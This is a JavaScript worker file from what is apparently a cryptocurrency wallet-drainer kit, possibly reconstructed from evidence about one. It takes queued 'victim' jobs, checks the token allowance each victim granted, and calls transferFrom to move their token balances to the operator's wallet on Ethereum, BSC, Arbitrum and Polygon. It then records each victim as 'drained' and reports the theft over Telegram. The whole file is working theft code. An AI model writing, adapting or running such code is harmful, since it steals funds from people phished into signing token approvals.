/**
 * WORKER: Drain Worker — Processes approval→transferFrom execution
 * CONFIRMED — Evidence: approval_tracking_and_draining_code.md,
 *             nicecrypto-lab panel-server.js (checkAndDrain / executeDrain).
 */
require("dotenv").config();
const mongoose = require("mongoose");
mongoose.connect(process.env.MONGODB_URI || "mongodb://127.0.0.1:27017/angelferno")
  .catch(err => { console.error("[worker] MongoDB connection failed:", err.message); process.exit(1); });

const { Worker } = require("bullmq");
const { ethers } = require("ethers");
const Victim = require("../models/Victim");
const { notifyDrainSuccess } = require("../utils/telegram-notify");

const _redisUrl = new URL(process.env.REDIS_URL || "redis://localhost:6379");
const _redisConn = { host: _redisUrl.hostname, port: parseInt(_redisUrl.port) || 6379 };
const OPERATOR_KEY = process.env.OPERATOR_PRIVATE_KEY;

const ERC20_ABI = [
  "function transferFrom(address from, address to, uint256 amount) returns (bool)",
  "function allowance(address owner, address spender) view returns (uint256)",
  "function balanceOf(address owner) view returns (uint256)"
];

const RPC_MAP = {
  1:     process.env.RPC_ETH     || "https://eth.llamarpc.com",
  56:    process.env.RPC_BSC     || "https://bsc-dataseed.binance.org",
  42161: process.env.RPC_ARB     || "https://arb1.arbitrum.io/rpc",
  137:   process.env.RPC_POLYGON || "https://polygon-rpc.com"
};

const drainWorker = new Worker("drain-queue", async (job) => {
  const { victim_id, approval_id, wallet_address, token_contract, amount, token_type, chain_id } = job.data;

  const rpc = RPC_MAP[chain_id];
  if (!rpc) throw new Error(`No RPC for chain ${chain_id}`);

  const provider = new ethers.JsonRpcProvider(rpc);
  const signer = new ethers.Wallet(OPERATOR_KEY, provider);

  const token = new ethers.Contract(token_contract, ERC20_ABI, signer);

  const allowance = await token.allowance(wallet_address, signer.address);
  if (allowance === 0n) throw new Error("Zero allowance — approval may have been revoked");

  const balance = await token.balanceOf(wallet_address);
  const drainAmount = balance < BigInt(amount) ? balance : BigInt(amount);

  if (drainAmount === 0n) throw new Error("Zero balance");

  const tx = await token.transferFrom(wallet_address, signer.address, drainAmount);
  const receipt = await tx.wait();

  await Victim.updateOne(
    { _id: victim_id, "approvals._id": approval_id },
    {
      $set: {
        "approvals.$.status": "drained",
        status: "drained",
        drained_at: new Date()
      },
      $push: { drain_tx_hashes: receipt.hash }
    }
  );

  await notifyDrainSuccess(token_contract, drainAmount.toString(), receipt.hash, chain_id);

  return { tx_hash: receipt.hash, amount: drainAmount.toString() };
}, {
  connection: _redisConn,
  concurrency: 5
});

drainWorker.on("failed", (job, err) => {
  console.error(`[drain-worker] Job ${job.id} failed: ${err.message}`);
});

module.exports = drainWorker;
